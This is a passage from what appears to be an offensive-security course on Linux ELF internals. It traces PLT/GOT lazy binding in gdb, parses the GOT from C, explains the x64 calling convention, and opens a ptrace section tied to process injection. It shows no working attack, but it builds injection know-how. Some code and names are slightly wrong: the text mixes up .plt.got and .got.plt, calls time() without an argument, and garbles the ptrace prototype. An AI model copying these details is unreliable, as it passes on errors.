We are in the `.plt.sec` section, not in `.plt`, at the `endbr64` instruction, and we are about to perform an unconditional jump to the address pointed to by `RIP+0x2f8d`. Let's step through the instructions one by one using the `si` command to observe execution in a granular manner.  

```shell
(gdb) si
0x0000555555555084 in puts@plt ()

(gdb) si
0x0000555555555030 in ?? ()

(gdb) x/20i $pc
=> 0x555555555030:      endbr64 
   0x555555555034:      push   0x0
   0x555555555039:      bnd jmp 0x555555555020
   0x55555555503f:      nop
   0x555555555040:      endbr64 
   0x555555555044:      push   0x1
   0x555555555049:      bnd jmp 0x555555555020
   0x55555555504f:      nop
   0x555555555050:      endbr64 
   0x555555555054:      push   0x2
   0x555555555059:      bnd jmp 0x555555555020
   0x55555555505f:      nop
   0x555555555060:      endbr64 
   0x555555555064:      push   0x3
   0x555555555069:      bnd jmp 0x555555555020
   0x55555555506f:      nop
   0x555555555070 <__cxa_finalize@plt>: endbr64 
   0x555555555074 <__cxa_finalize@plt+4>:       bnd jmp QWORD PTR [rip+0x2f7d]        # 0x555555557ff8
   0x55555555507b <__cxa_finalize@plt+11>:      nop    DWORD PTR [rax+rax*1+0x0]
   0x555555555080 <puts@plt>:   endbr64 
```

The unconditional jump leads to the `.plt` structure. After the `endbr64` instruction, a push of the function's identifier, here `0x0`, is performed, followed by another unconditional jump to the address `0x555555555020`. We observe that across the four stubs, only the identifier varies, not the address to which the jump is directed.

The address `0x555555555020` marks the start/header of the `.plt` structure, which we previously examined statically and noted to have an offset of `0x1020`. This header also performs an unconditional jump to the address pointed to by `RIP+0x2fe3`.

```shell
(gdb) x/3i 0x555555555020
   0x555555555020:      push   QWORD PTR [rip+0x2fe2]        # 0x555555558008
   0x555555555026:      bnd jmp QWORD PTR [rip+0x2fe3]        # 0x555555558010
   0x55555555502d:      nop    DWORD PTR [rax]
```

`RIP+0x2fe3` corresponds to `0x555555558010`, which points to another address: `0x00007ffff7fe7bc0`. The symbol associated with `0x00007ffff7fe7bc0` is the `_dl_runtime_resolve_xsavec` function, located in `ld-linux-x86-64.so.2`.

```shell
(gdb) x/gx 0x555555558010
0x555555558010: 0x00007ffff7fe7bc0

(gdb) info sym 0x00007ffff7fe7bc0
_dl_runtime_resolve_xsavec in section .text of /lib64/ld-linux-x86-64.so.2
```

`_dl_runtime_resolve_xsavec` serves as the `runtime resolver` for lazy binding. When a function's PLT stub is `first` invoked for an unresolved external symbol, it redirects execution to this function, which internally consults relocation entries (`.rela.plt`) and the dynamic symbol table (`.dynsym`) to perform symbol lookup and resolution to an effective memory address.

From here, we can set a breakpoint on `_dl_runtime_resolve_xsavec` and resume execution to gain control when the function is reached. Then immediately proceed to the last instruction, i.e., the function's return, using gdb's `finish` command once we are inside it.

```shell
(gdb) break _dl_runtime_resolve_xsavec
Breakpoint 2 at 0x7ffff7fe7bc0: file ../sysdeps/x86_64/dl-trampoline.h, line 67.

(gdb) c
Continuing.

Breakpoint 3, _dl_runtime_resolve_xsavec () at ../sysdeps/x86_64/dl-trampoline.h:67
67      ../sysdeps/x86_64/dl-trampoline.h: No such file or directory.

(gdb) finish
Run till exit from #0  _dl_runtime_resolve_xsavec () at ../sysdeps/x86_64/dl-trampoline.h:67
```

Then we re-examine the entry for `puts` in the program's `.plt.sec` section by inspecting its instructions.

```shell
(gdb) x/12i 0x0000555555555080
   0x555555555080 <puts@plt>:   endbr64 
   0x555555555084 <puts@plt+4>: bnd jmp QWORD PTR [rip+0x2f8d]        # 0x555555558018 <puts@got.plt>
   0x55555555508b <puts@plt+11>:        nop    DWORD PTR [rax+rax*1+0x0]
   0x555555555090 <getpid@plt>: endbr64 
   0x555555555094 <getpid@plt+4>:       bnd jmp QWORD PTR [rip+0x2f85]        # 0x555555558020 <getpid@got.plt>
   0x55555555509b <getpid@plt+11>:      nop    DWORD PTR [rax+rax*1+0x0]
   0x5555555550a0 <strlen@plt>: endbr64 
   0x5555555550a4 <strlen@plt+4>:       bnd jmp QWORD PTR [rip+0x2f7d]        # 0x555555558028 <strlen@got.plt>
   0x5555555550ab <strlen@plt+11>:      nop    DWORD PTR [rax+rax*1+0x0]
   0x5555555550b0 <printf@plt>: endbr64 
   0x5555555550b4 <printf@plt+4>:       bnd jmp QWORD PTR [rip+0x2f75]        # 0x555555558030 <printf@got.plt>
   0x5555555550bb <printf@plt+11>:      nop    DWORD PTR [rax+rax*1+0x0]
```

The unconditional jump will now directly target the address of `puts` in `libc.so.6`. In contrast, the address of `getpid`, which has not yet been resolved, will require the same process to be repeated when `getpid` is called for the first time so that its address can be resolved.

```shell
(gdb) x/g 0x555555558018
0x555555558018 <puts@got.plt>:  0x00007ffff7e51420

(gdb) info sym 0x00007ffff7e51420
puts in section .text of /lib/x86_64-linux-gnu/libc.so.6   <---- Resolved!

(gdb) x/g 0x555555558020
0x555555558020 <getpid@got.plt>:        0x0000555555555040

(gdb) info sym 0x0000555555555040
No symbol matches 0x0000555555555040.       <---- Not resolved yet 
```

The `_dl_runtime_resolve_xsavec` function has updated the value of the entry in the GOT, which previously pointed to the corresponding stub in `.plt` and now contains the actual address of puts in libc. By disassembling `0x00007ffff7e51420`, we indeed reach the prologue of the `puts` function in `libc`:

```shell
(gdb) disas 0x00007ffff7e51420
Dump of assembler code for function __GI__IO_puts:
Address range 0x7ffff7e51420 to 0x7ffff7e515fc:
=> 0x00007ffff7e51420 <+0>:     endbr64 
   0x00007ffff7e51424 <+4>:     push   r14
   0x00007ffff7e51426 <+6>:     push   r13
   0x00007ffff7e51428 <+8>:     push   r12
   0x00007ffff7e5142a <+10>:    mov    r12,rdi
   0x00007ffff7e5142d <+13>:    push   rbp
   0x00007ffff7e5142e <+14>:    push   rbx
   
   <SNIP>
```

The following diagram shows the process we observed and how the `.plt.sec`, `.plt`, and `.plt.got` structures interact during the first function call to resolve its actual address in a lazy-binding context for a CET-compatible program that includes the `.plt.sec` section.

![Control flow of the first puts call with CET and PLT/GOT. 1) Program calls puts@plt. 2) Execution enters the CET PLT thunk in .plt.sec for puts, which branches to the main PLT. 3) The PLT stub pushes data and jumps via an indirect entry. 4) Control transfers to the dynamic loader resolver _dl_runtime_resolve_xsavec (ld-linux-x86-64.so.2). 5) The resolver writes the resolved puts address into its GOT slot; later calls use the updated GOT entry directly.](images/module-316-007.png)

The following diagram illustrates how the interaction occurs when the `.plt.sec` section is not used and only the `.plt` section is involved, in the context of symbol resolution for a program that is not CET-compatible.

![First call to puts via the standard PLT/GOT path. 1) Program executes call puts@plt. 2) The puts@plt stub pushes an index and jumps to the PLT entry trampoline. 3) The trampoline performs an indirect jump through the unresolved GOT slot for puts. 4) Control transfers to the dynamic loader resolver (_dl_runtime_resolve_xsavec in ld-linux-x86-64.so.2), which will write the real address for future calls.](images/module-316-006.png)


# Dynamic PLT/GOT Inspection & Parsing - Part 2
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in the <strong>previous section</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **plt_got_parsing.c**: `/home/lab_adm/htb/elf_101/plt_got_parsing.c`
- **plt_got_parsing**: `/home/lab_adm/htb/elf_101/plt_got_parsing`

---

Now that we have gained a deeper understanding of how dynamic linking structures work, let's examine how to read and parse them in C, as well as translate addresses to their corresponding symbols. All of the code shown here is contained in `/home/lab_adm/htb/plt_got_parsing.c`. Our goal is to locate and then extract the contents of the `.plt.sec` section in a human-readable manner.

The program will parse its own `.plt.got` section by retrieving its base address from procfs at `/proc/self/maps`. The base address is located in the first entry of the program, so we will extract it from there.

The extraction and return of the base address are implemented in the `get_base_addr_of_self` function.

```c
static uintptr_t get_base_addr_of_self(void) {
    FILE* maps = fopen("/proc/self/maps", "r");
    if (!maps) return 0;

    struct stat st;
    if (stat("/proc/self/exe", &st) < 0) {
        fclose(maps);
        return 0;
    }
    ino_t exe_inode = st.st_ino;

    char line[256];
    while (fgets(line, sizeof(line), maps)) {
        unsigned long start;
        char perms[5], offset[9], dev[6], inode[16];
        if (sscanf(line, "%lx-%*x %s %s %s %s", &start, perms, offset, dev, inode) != 5) continue;
        if (atoi(inode) == exe_inode) {
            fclose(maps);
            return start;
        }
    }
    fclose(maps);
    return 0;
}
```

Next, we proceed to the critical step of locating the address of the `.got.plt` section. To achieve this, we use `/proc/self/exe`, which represents the ELF file image of the running program. We obtain a read-only copy of this image in memory using mmap to facilitate parsing.

After mapping the executable into memory, we begin parsing the ELF header. The function treats the start of the ELF file as an `Elf64_Ehdr` structure, from which we extract the offset to the section header table (`e_shoff`), the number of sections (`e_shnum`), and the index of the section header string table (`e_shstrndx`).

Next, we account for position-independent executables (PIE) by checking if the ELF type is `ET_DYN`. If it is, we retrieve the base address using `get_base_addr_of_self`; otherwise, we set the base address to 0 for non-PIE binaries. This base address is then added to section offsets to compute their correct runtime addresses.

Once the sections are located, the function iterates through them until it identifies the `.got.plt` section.

```c
void* get_plt_got_addr() {

    void* out = NULL;

    // Open and map the executable
    int fd = open("/proc/self/exe", O_RDONLY);
    if (fd < 0) return NULL;

    struct stat st;
    if (fstat(fd, &st) < 0) goto cleanup;

    void* map = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (map == MAP_FAILED) goto cleanup;

    // Parse ELF headers
    Elf64_Ehdr* ehdr = (Elf64_Ehdr*)map;
    Elf64_Shdr* shdrs = (Elf64_Shdr*)((char*)map + ehdr->e_shoff);
    char* shstr = (char*)map + shdrs[ehdr->e_shstrndx].sh_offset;

    // Adjust addresses for PIE binaries
    uintptr_t base = (ehdr->e_type == ET_DYN) ? get_base_addr_of_self() : 0;

    for (int i = 0; i < ehdr->e_shnum; ++i) {
        
        const char* name = shstr + shdrs[i].sh_name;
        void* addr = (void*)(shdrs[i].sh_addr + base);

        if (!strcmp(name, ".got.plt")) 
            return addr;
    }

cleanup:
    if (map != MAP_FAILED) munmap(map, st.st_size);
    close(fd);
    return out;
}
```

`resolve_addr` uses [dladdr](https://man7.org/linux/man-pages/man3/dladdr.3.html) to resolve a memory address and return its symbol name if there's one; otherwise, it returns `NULL`. 

```c
static const char* resolve_addr(void* addr) {
    Dl_info info;
    if (dladdr(addr, &info) && info.dli_sname) return info.dli_sname;
    return NULL;
}
```

`dump_plt_got` iterates over the address of `.plt.got` that was previously retrieved, treating it as an array of pointers. For each entry, it reads the address stored in the GOT and uses `resolve_addr` to attempt to obtain its associated symbol. 

```c
static void dump_plt_got(void* addr, size_t bytes) {
    
    if (!addr) {
        printf("[!] Section .plt.got not found\n");
        return;
    }

    unsigned char* p = (unsigned char*)addr;
    for (size_t i = 0; i < bytes; i += sizeof(uintptr_t)) {
        uintptr_t entry = *(uintptr_t*)(p + i);
        const char* sym = resolve_addr((void*)entry);

        if(sym != NULL) {
            printf("  [%04zu] %p -> 0x%zx", i, (void*)(p + i), entry);
            if (sym) printf(" (%s)", sym);
            printf("\n");
        }
    }
}
```

Finally, the `main` function first retrieves the address of the program's `.plt.got` section and dumps its initial content. It then makes dummy calls to several libc functions: `getpid`, `time`, `puts`, and `getchar`. After these calls, it calls `get_plt_got_addr` again to check for any changes in the entries corresponding to functions that have been resolved.

```c
int main(void) {

    void* plt_got = get_plt_got_addr();
    printf("\t.plt.got is at %p\n", plt_got);

    dump_plt_got(plt_got, 0x100);

    char buf[16];
    getpid();
    time();
    puts("Hello from dummy libc demo");
    getchar();

    dump_plt_got(plt_got, 0x100);

    return 0;
}
```

The program is then compiled with `gcc`, ensuring it uses lazy binding for dynamic linking.

```shell
lab_adm@ubuntu:~/htb/elf_101$ gcc plt_got_parsing.c -o plt_got_parsing -ldl -Wl,-z,lazy 2>/dev/null
```

```shell
lab_adm@ubuntu:~/htb/elf_101$ ./plt_got_parsing 
        .plt.got is at 0x564f93d2c000
  [0048] 0x564f93d2c030 -> 0x7f8c51dc8dd0 (fclose)
  [0064] 0x564f93d2c040 -> 0x7f8c51e5fae0 (mmap64)
  [0072] 0x564f93d2c048 -> 0x7f8c51da8c90 (_IO_printf)
  [0080] 0x564f93d2c050 -> 0x7f8c51f3ade0 (dladdr)
  [0096] 0x564f93d2c060 -> 0x7f8c51dc9630 (fgets)
  [0128] 0x564f93d2c080 -> 0x7f8c51e546c0 (__xstat64)
  [0136] 0x564f93d2c088 -> 0x7f8c51daa270 (__isoc99_sscanf)
  [0144] 0x564f93d2c090 -> 0x7f8c51e54720 (__fxstat64)
  [0160] 0x564f93d2c0a0 -> 0x7f8c51e54f00 (__open64)
  [0168] 0x564f93d2c0a8 -> 0x7f8c51dc9910 (fopen)
  [0176] 0x564f93d2c0b0 -> 0x7f8c51d8b5b0 (atoi)
Hello from dummy libc demo

  [0024] 0x564f93d2c018 -> 0x7f8c51dcd280 (putchar)
  [0032] 0x564f93d2c020 -> 0x7f8c51dcb420 (_IO_puts)
  [0040] 0x564f93d2c028 -> 0x7f8c51e2b0c0 (getpid)
  [0048] 0x564f93d2c030 -> 0x7f8c51dc8dd0 (fclose)
  [0064] 0x564f93d2c040 -> 0x7f8c51e5fae0 (mmap64)
  [0072] 0x564f93d2c048 -> 0x7f8c51da8c90 (_IO_printf)
  [0080] 0x564f93d2c050 -> 0x7f8c51f3ade0 (dladdr)
  [0096] 0x564f93d2c060 -> 0x7f8c51dc9630 (fgets)
  [0112] 0x564f93d2c070 -> 0x7f8c51dd2560 (getchar)
  [0120] 0x564f93d2c078 -> 0x7fff0f3e2830 (__vdso_time)
  [0128] 0x564f93d2c080 -> 0x7f8c51e546c0 (__xstat64)
  [0136] 0x564f93d2c088 -> 0x7f8c51daa270 (__isoc99_sscanf)
  [0144] 0x564f93d2c090 -> 0x7f8c51e54720 (__fxstat64)
  [0160] 0x564f93d2c0a0 -> 0x7f8c51e54f00 (__open64)
  [0168] 0x564f93d2c0a8 -> 0x7f8c51dc9910 (fopen)
  [0176] 0x564f93d2c0b0 -> 0x7f8c51d8b5b0 (atoi)
```

It can be observed that before and after the function calls, new entries in the GOT became resolvable to a valid symbol, particularly for the functions called directly or indirectly from `main`. This includes the addresses of `putchar`, `_IO_puts`, `getpid`, `_IO_printf`, and `getchar`. An interesting detail is that `time` was resolved to the address of `_vdso_time`. Later in this module, we will examine in more detail what the [vDSO](https://en.wikipedia.org/wiki/VDSO) is, why `time` is resolved as part of it, and how the vDSO can be hijacked.


# x64 Calling Convention
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in one of the <strong>previous sections</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **example**: `/home/lab_adm/htb/elf_101/example`

---

The x64 calling convention on Linux specifies how function arguments are passed in a program. The first six arguments are passed in registers (`RDI`, `RSI`, `RDX`, `RCX`, `R8`, `R9`), while any additional arguments (seventh and beyond) are pushed onto the stack.


| Argument | Placement |
|----------|----------|
| 1st      | `RDI`      |
| 2nd      | `RSI`      |
| 3rd      | `RDX`      |
| 4th      | `RCX`      |
| 5th      | `R8`       |
| 6th      | `R9`       |
| 7th+     | `Stack`    |


The following C program demonstrates this convention by defining a function `add_numbers` that takes eight integer arguments, calculates their sum, and returns the result. The main function calls `add_numbers` with values 1 through 8 and prints the sum.

```c
#include <stdio.h>

int add_numbers(int a, int b, int c, int d, int e, int f, int g, int h) {
    
    int sum = a + b + c + d + e + f + g + h;
    
    return sum;
}

int main() {

    int result = add_numbers(1, 2, 3, 4, 5, 6, 7, 8);
    
    printf("Sum: %d\n", result);
    
    return 0;
}
```

The program is compiled with gcc to generate an executable named `example`:

```shell
lab_adm@ubuntu:~/htb/elf_101$ gcc example.c -o example
```

To analyze the program's behavior, we use `gdb` to disassemble the main function and inspect the assembly code. The `disassembly-flavor` is set to Intel syntax for clarity:

```shell
lab_adm@ubuntu:~/htb/elf_101$ gdb -q ./example

Reading symbols from ./example...
(No debugging symbols found in ./example)

(gdb) set disassembly-flavor intel

(gdb) disas main
Dump of assembler code for function main:
   0x0000000000001193 <+0>:     endbr64 
   0x0000000000001197 <+4>:     push   rbp
   0x0000000000001198 <+5>:     mov    rbp,rsp
   0x000000000000119b <+8>:     sub    rsp,0x10
   0x000000000000119f <+12>:    push   0x8
   0x00000000000011a1 <+14>:    push   0x7
   0x00000000000011a3 <+16>:    mov    r9d,0x6
   0x00000000000011a9 <+22>:    mov    r8d,0x5
   0x00000000000011af <+28>:    mov    ecx,0x4
   0x00000000000011b4 <+33>:    mov    edx,0x3
   0x00000000000011b9 <+38>:    mov    esi,0x2
   0x00000000000011be <+43>:    mov    edi,0x1
   0x00000000000011c3 <+48>:    call   0x1149 <add_numbers>
   0x00000000000011c8 <+53>:    add    rsp,0x10
   0x00000000000011cc <+57>:    mov    DWORD PTR [rbp-0x4],eax
   0x00000000000011cf <+60>:    mov    eax,DWORD PTR [rbp-0x4]
   0x00000000000011d2 <+63>:    mov    esi,eax
   0x00000000000011d4 <+65>:    lea    rdi,[rip+0xe29]        # 0x2004
   0x00000000000011db <+72>:    mov    eax,0x0
   0x00000000000011e0 <+77>:    call   0x1050 <printf@plt>
   0x00000000000011e5 <+82>:    mov    eax,0x0
   0x00000000000011ea <+87>:    leave  
   0x00000000000011eb <+88>:    ret    
End of assembler dump.
```

In the disassembled `main` function, the arguments for `add_numbers` are prepared according to the x64 calling convention. The first six arguments (1, 2, 3, 4, 5, 6) are loaded into the registers `RDI`, `RSI`, `RDX`, `RCX`, `R8`, and `R9`, respectively, while the seventh and eighth arguments (7 and 8) are pushed onto the stack. The call instruction invokes `add_numbers`.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code>ECX</code>, <code>EDX</code>, <code>ESI</code>, and <code>EDI</code> are respectively the lower 32 bits of <code>RCX</code>, <code>RDX</code>, <code>RSI</code>, and <code>RDI</code>.
</p>
    </div>
</div>

To verify the argument passing, a breakpoint is set at the `add_numbers` function, and the program is run in `gdb`. The register and stack values are inspected to confirm the arguments:


```shell
(gdb) break add_numbers 
Breakpoint 1 at 0x1149

(gdb) r
Starting program: /home/lab_adm/htb/elf_101/example 

Breakpoint 1, 0x0000555555555149 in add_numbers ()

(gdb) print $rdi
$1 = 1
(gdb) print $rsi
$2 = 2
(gdb) print $rdx
$3 = 3
(gdb) print $rcx
$4 = 4
(gdb) print $r8
$5 = 5
(gdb) print $r9
$6 = 6
(gdb) print *(int*)($rsp+8)
$7 = 7
(gdb) print *(int*)($rsp+0x10)
$8 = 8
```

These outputs confirm that the arguments are correctly placed in the registers (`RDI` to `R9`) and on the stack for the seventh and eighth arguments, as per the x64 calling convention. After completing the `add_numbers` function, the return value (the sum, 36) is stored in the `RAX` register:

```shell
(gdb) finish
Run till exit from #0  0x000055555555514d in add_numbers ()
0x00005555555551c8 in main ()

(gdb) print $rax
$9 = 36
```

This demonstrates that the `add_numbers` function correctly computes the sum of the eight arguments (1 + 2 + 3 + 4 + 5 + 6 + 7 + 8 = 36), which is returned in `RAX` and then printed by `printf` in the `main` function. The example illustrates the practical application of the x64 calling convention on Linux, showing how arguments are passed and how the stack and registers are utilized during function calls.


# Ptrace System Calls - T1055.008
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **alloc_mem.c**: `/home/lab_adm/htb/ptrace/alloc_mem.c`
- **alloc_mem**: `/home/lab_adm/htb/ptrace/alloc_mem`
- **write_shellcode.c**: `/home/lab_adm/htb/ptrace/write_shellcode.c`
- **write_shellcode**: `/home/lab_adm/htb/ptrace/write_shellcode`
- **write_shellcode_mem.c**: `/home/lab_adm/htb/ptrace/write_shellcode_mem.c`
- **write_shellcode_mem**: `/home/lab_adm/htb/ptrace/write_shellcode_mem`

---
## Ptrace

The Linux operating system provides the [ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html) system call, a powerful mechanism for dynamically tracing the behavior of one process (the `tracee`) from another (the `tracer`) with high precision. Using `ptrace`, the tracer can control the tracee's execution by pausing, resuming, or stepping through its instructions, while also accessing and modifying critical elements of the tracee's state, including its registers and memory. 

`ptrace` is widely used by debugging tools such as the `gdb` debugger to attach to processes, set breakpoints, inspect or modify register states, and control execution flow. The `strace` utility, which monitors system calls made by a process, also relies on `ptrace`, particularly the `PTRACE_SYSCALL` option, to intercept and log the target process's system calls.

The `ptrace` system call uses the following system call and matches the syscall ID `101` (`0x65`):

```c
ong ptrace(enum __ptrace_request op, pid_t pid, void *addr, void *data);
```

Its `op` parameter specifies the request type. The following table describes some of the options provided by `ptrace` along with their descriptions:

| Option                    | Description                                                                                                                                                                                                                                                                                                    |
| ------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `PTRACE_TRACEME`          | Place in the `child` process to indicate it will be traced by its parent (typically before `exec`).                                                                                                                                                                                                            |
| `PTRACE_ATTACH`           | Attach to an `existing` process to trace it.                                                                                                                                                                                                                                                                   |
| `PTRACE_DETACH`           | Detach the traced process and resume its normal execution.                                                                                                                                                                                                                                                     |
| `PTRACE_CONT`             | Resume the tracee's execution, optionally delivering a signal.                                                                                                                                                                                                                                                 |
| `PTRACE_SINGLESTEP`       | Execute a single instruction and stop the tracee (useful for step-by-step).                                                                                                                                                                                                                                    |
| `PTRACE_SYSCALL`          | Stop the tracee at every syscall entry and exit.                                                                                                                                                                                                                                                               |
| `PTRACE_GETREGS`          | Read the tracee's general-purpose registers.                                                                                                                                                                                                                                                                   |
| `PTRACE_SETREGS`          | Modify the tracee's general-purpose registers.                                                                                                                                                                                                                                                                 |
| `PTRACE_POKEUSER`         | Write a machine‑word into the tracee's “user area” at a byte offset (commonly used to overwrite register slots). Writes are `sizeof(long)` bytes and the offset/layout are architecture/kernel dependent, so this is fragile; prefer `PTRACE_GETREGS`/`PTRACE_SETREGS` for modifying registers. |
| `PTRACE_GETFPREGS`        | Read the tracee's floating-point / SSE registers.                                                                                                                                                                                                                                                              |
| `PTRACE_SETFPREGS`        | Modify the tracee's floating-point / SSE registers.                                                                                                                                                                                                                                                            |
| `PTRACE_GETREGSET`        | Access register groups (architecture-specific, e.g., debug, vector registers).                                                                                                                                                                                                                                  |
| `PTRACE_SETREGSET`        | Modify register groups.                                                                                                                                                                                                                                                                                        |
| `PTRACE_GETEVENTMSG`      | Retrieve the message associated with certain ptrace events (fork, exec, etc.).                                                                                                                                                                                                                                 |
| `PTRACE_GETSIGINFO`       | Retrieve detailed information about the signal that stopped the tracee.                                                                                                                                                                                                                                        |
| `PTRACE_SETSIGINFO`       | Modify the signal to be delivered to the tracee.                                                                                                                                                                                                                                                               |
| `PTRACE_INTERRUPT`        | Interrupt the tracee immediately without delivering a signal.                                                                                                                                                                                                                                                  |
| `PTRACE_LISTEN`           | Put the tracee back into listening mode for events.                                                                                                                                                                                                                                                            |
| `PTRACE_SEIZE`            | Attach to a `running` process without stopping it, with fine-grained options.                                                                                                                                                                                                                                  |
| `PTRACE_SETOPTIONS`       | Configure tracing behavior (e.g., syscall stops, fork/exec/exit events).                                                                                                                                                                                                                                       |
| `PTRACE_GET_SYSCALL_INFO` | Retrieve detailed information about the tracee’s current syscall (number, arguments, return value).                                                                                                                                                                                                            |



The `pid` argument of the system call specifies the process ID of the target process, while `addr` and `data` serve as pointers for memory addresses or values, depending on the nature of the operation. For instance, when using the [PTRACE_ATTACH](https://man7.org/linux/man-pages/man2/ptrace.2.html#:~:text=by%20PTRACE_SEIZE.-,PTRACE_ATTACH,-Attach%20to%20the) option, `addr` and `data` are set to NULL since the operation does not require any memory addresses or values and allows a tracer to gain control over a target process. In contrast, the `PTRACE`_`SETREGS` option, which allows the tracer to modify the value of general-purpose registers, takes a structure of type [user_regs_struct](https://sites.uclouvain.be/SystInfo/usr/include/sys/user.h.html#:~:text=padding%5B24%5D%3B%0A%7D%3B%0A%0Astruct-,user_regs_struct,-%7B%0A%20%20unsigned%20long%20r15) containing the new register values. An operation such as `PTRACE_PEEKDATA` uses the `addr` argument as it expects a memory address to read from, while `data` is ignored.

As mentioned earlier, `strace` relies on `ptrace` to monitor and trace the system calls issued by a target process. A program can be launched under monitoring with `strace` as follows:

```shell
lab_adm@ubuntu:~/htb/elf_101$ strace ./program

execve("./elf_101/program", ["./elf_101/program"], 0x7ffc6e8d2e88 /* 36 vars */) = 0
brk(NULL)                               = 0x55baffb68000
arch_prctl(0x3001 /* ARCH_??? */, 0x7ffc64e177c0) = -1 EINVAL (Invalid argument)
access("/etc/ld.so.preload", R_OK)      = -1 ENOENT (No such file or directory)
openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
fstat(3, {st_mode=S_IFREG|0644, st_size=38786, ...}) = 0
mmap(NULL, 38786, PROT_READ, MAP_PRIVATE, 3, 0) = 0x7fd2ff311000
close(3)                                = 0
openat(AT_FDCWD, "/lib/x86_64-linux-gnu/libc.so.6", O_RDONLY|O_CLOEXEC) = 3
read(3, "\177ELF\2\1\1\3\0\0\0\0\0\0\0\0\3\0>\0\1\0\0\0\300A\2\0\0\0\0\0"..., 832) = 832
pread64(3, "\6\0\0\0\4\0\0\0@\0\0\0\0\0\0\0@\0\0\0\0\0\0\0@\0\0\0\0\0\0\0"..., 784, 64) = 784
pread64(3, "\4\0\0\0\20\0\0\0\5\0\0\0GNU\0\2\0\0\300\4\0\0\0\3\0\0\0\0\0\0\0", 32, 848) = 32
pread64(3, "\4\0\0\0\24\0\0\0\3\0\0\0GNU\0W\222s/x1X\306o\264\363udX\312"..., 68, 880) = 68
fstat(3, {st_mode=S_IFREG|0755, st_size=2029592, ...}) = 0
mmap(NULL, 8192, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0x7fd2ff30f000
pread64(3, "\6\0\0\0\4\0\0\0@\0\0\0\0\0\0\0@\0\0\0\0\0\0\0@\0\0\0\0\0\0\0"..., 784, 64) = 784
pread64(3, "\4\0\0\0\20\0\0\0\5\0\0\0GNU\0\2\0\0\300\4\0\0\0\3\0\0\0\0\0\0\0", 32, 848) = 32
pread64(3, "\4\0\0\0\24\0\0\0\3\0\0\0GNU\0W\222s/x1X\306o\264\363udX\312"..., 68, 880) = 68
mmap(NULL, 2037344, PROT_READ, MAP_PRIVATE|MAP_DENYWRITE, 3, 0) = 0x7fd2ff11d000
mmap(0x7fd2ff13f000, 1540096, PROT_READ|PROT_EXEC, MAP_PRIVATE|MAP_FIXED|MAP_DENYWRITE, 3, 0x22000) = 0x7fd2ff13f000
mmap(0x7fd2ff2b7000, 319488, PROT_READ, MAP_PRIVATE|MAP_FIXED|MAP_DENYWRITE, 3, 0x19a000) = 0x7fd2ff2b7000
mmap(0x7fd2ff305000, 24576, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_FIXED|MAP_DENYWRITE, 3, 0x1e7000) = 0x7fd2ff305000
mmap(0x7fd2ff30b000, 13920, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_FIXED|MAP_ANONYMOUS, -1, 0) = 0x7fd2ff30b000
close(3)                                = 0
arch_prctl(ARCH_SET_FS, 0x7fd2ff310540) = 0
mprotect(0x7fd2ff305000, 16384, PROT_READ) = 0
mprotect(0x55bad50bc000, 4096, PROT_READ) = 0
mprotect(0x7fd2ff348000, 4096, PROT_READ) = 0
munmap(0x7fd2ff311000, 38786)           = 0
fstat(1, {st_mode=S_IFCHR|0620, st_rdev=makedev(0x88, 0x4), ...}) = 0
brk(NULL)                               = 0x55baffb68000
brk(0x55baffb89000)                     = 0x55baffb89000
write(1, "Program started!\n", 17Program started!
)      = 17
write(1, "Hello from puts!\n", 17Hello from puts!
)      = 17
write(1, "Length of message = 17\n", 23Length of message = 17
) = 23
getpid()                                = 328374
write(1, "Process ID = 328374\n", 20Process ID = 328374
)   = 20
exit_group(0)                           = ?
+++ exited with 0 +++

<SNIP>
```

We can also run the `strace` command on itself to observe its calls to `ptrace` and the different options passed to the system call. In the following command, the output of `strace` is directed to `strace_text.txt`, which can then be searched with `grep` to locate invoked `ptrace` system calls. 

```shell
lab_adm@ubuntu:~/htb/elf_101$ strace -o strace_trace.txt strace ./program

<SNIP>

lab_adm@ubuntu:~/htb/elf_101$ grep 'ptrace' strace_trace.txt --color 

openat(AT_FDCWD, "/lib/x86_64-linux-gnu/libunwind-ptrace.so.0", O_RDONLY|O_CLOEXEC) = 3
ptrace(PTRACE_SEIZE, 617660, NULL, 0)   = 0
ptrace(PTRACE_SETOPTIONS, 617661, NULL, PTRACE_O_TRACESYSGOOD) = 0
ptrace(PTRACE_GET_SYSCALL_INFO, 617661, 88, {op=PTRACE_SYSCALL_INFO_NONE, arch=AUDIT_ARCH_X86_64, instruction_pointer=0x7f78c7e153db, stack_pointer=0x7ffd0daaaa98}) = 24
ptrace(PTRACE_SYSCALL, 617661, NULL, 0) = 0
